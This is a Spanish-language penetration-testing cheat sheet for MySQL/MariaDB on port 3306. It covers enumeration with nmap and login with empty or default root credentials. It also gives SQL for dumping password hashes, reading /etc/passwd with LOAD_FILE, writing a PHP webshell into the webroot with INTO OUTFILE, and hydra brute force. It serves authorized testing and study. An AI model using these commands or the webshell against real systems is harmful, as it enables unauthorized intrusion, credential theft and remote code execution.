# MySQL / MariaDB (3306)

> Base de datos relacional. En footprinting buscamos **acceso** (root sin contraseña, credenciales encontradas), y una vez dentro: **volcar datos** (credenciales de apps, hashes de usuarios web), **leer/escribir ficheros** y, en casos concretos, **RCE**.
> Qué buscamos: **login**, **datos sensibles**, **lectura/escritura de ficheros** (FILE privilege), versión vulnerable.

## 🧭 Ruta rápida

1. Prueba **acceso**: `root` sin contraseña / credenciales por defecto / las encontradas.
2. Si entras → **vuelca datos**: hashes de usuarios web, credenciales de apps.
3. ¿Privilegio **FILE** + webroot conocido? → `INTO OUTFILE` webshell → RCE; o `LOAD_FILE` para leer.
4. Prueba las credenciales de la BD en **SSH/SMB/web**.
- **Deja MySQL y pasa al siguiente si:** no hay acceso (vuelve si encuentras credenciales).

---

## 1. Detección y versión

```bash
nmap -p3306 -sV -sC $IP
nmap -p3306 --script "mysql-info,mysql-empty-password,mysql-users,mysql-databases,mysql-variables,mysql-audit" $IP
```
Fíjate si el servidor **permite conexiones remotas** (si no, necesitarás túnel desde la propia máquina — ver [../06-Pivoting-PortForwarding.md](../06-Pivoting-PortForwarding.md)).

## 2. Acceso

```bash
mysql -h $IP -u root                 # root sin contraseña
mysql -h $IP -u root -p              # pedirá contraseña
mysql -h $IP -u <user> -p<pass>      # sin espacio tras -p
# credenciales por defecto a probar: root:(vacío), root:root, root:toor, admin:admin
nmap -p3306 --script mysql-empty-password $IP
```

**Opciones:**

| Opción | Origen | Qué hace |
|--------|--------|----------|
| `mysql -h` | *host* | servidor al que conectar |
| `mysql -u` | *user* | usuario |
| `mysql -p` | *password* | contraseña (pegada: `-pPass`; vacío = la pregunta) |

## 3. Enumeración dentro de MySQL

```sql
SELECT version();
SELECT user();                       -- quién soy
SELECT @@version_compile_os;         -- SO
SHOW databases;
USE <db>;
SHOW tables;
DESCRIBE <tabla>;
SELECT * FROM <tabla>;
-- usuarios y privilegios de MySQL
SELECT user,host,authentication_string FROM mysql.user;
SHOW grants;
-- bases de apps web suelen tener tablas users/admin con hashes
SELECT user,password FROM users;
```

## 4. Lectura / escritura de ficheros (privilegio FILE)

```sql
-- ¿puedo leer/escribir ficheros?
SHOW VARIABLES LIKE 'secure_file_priv';   -- si está vacío, sin restricción de ruta
-- leer un fichero del sistema
SELECT LOAD_FILE('/etc/passwd');
-- escribir una webshell (si conoces el webroot y hay permiso)
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/sh.php';
```
> `secure_file_priv` vacío + privilegio FILE + webroot conocido = webshell → RCE.

## 5. RCE (casos concretos)

- **UDF (User Defined Functions)**: con privilegios de escritura en el directorio de plugins se puede cargar una librería que ejecute comandos (`lib_mysqludf_sys`). Es avanzado; documéntalo si lo usas.
- **Credenciales reutilizadas**: las de la BD suelen aparecer en `config.php`/`wp-config.php` y valen para SSH/SMB.

## 6. Fuerza bruta

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt $IP mysql
nmap -p3306 --script mysql-brute --script-args userdb=users.txt,passdb=pass.txt $IP
```

## 7. Qué llevarte

- [ ] Versión y SO.
- [ ] ¿Acceso? (root vacío / credenciales).
- [ ] Datos volcados: hashes de usuarios web, credenciales de apps → `loot/`.
- [ ] ¿Privilegio FILE + webroot? → webshell.
- [ ] Credenciales de la BD probadas en SSH/SMB/web.
